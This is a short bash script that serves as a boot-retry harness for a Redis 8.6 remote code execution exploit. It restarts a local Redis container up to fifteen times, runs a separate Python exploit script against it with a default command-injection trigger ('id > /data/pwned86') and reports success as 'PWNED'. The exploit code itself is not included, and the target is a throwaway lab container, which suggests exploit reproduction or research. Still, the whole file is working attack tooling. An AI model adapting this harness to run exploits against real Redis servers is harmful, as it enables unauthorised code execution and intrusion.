#!/bin/bash
# retry_864.sh — boot-retry wrapper for the 8.6 exploit.
set -u
SCRIPT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
TRIGGER="${1:-id > /data/pwned86}"
for i in $(seq 1 15); do
    echo "=== boot $i ==="
    docker rm -f r86 >/dev/null 2>&1
    docker run -d --name r86 -p 16486:6379 redis:8.6 \
        redis-server --requirepass exploitme >/dev/null
    sleep 1
    python3 "$SCRIPT_DIR/exploits/cve_2026_25589_redis864.py" \
        127.0.0.1 16486 exploitme "$TRIGGER" && {
        if docker exec r86 test -f /data/pwned86 2>/dev/null; then
            echo "[+] PWNED:"; docker exec r86 cat /data/pwned86; exit 0
        fi
    }
done
echo "[-] no luck after 15 boots"; exit 1
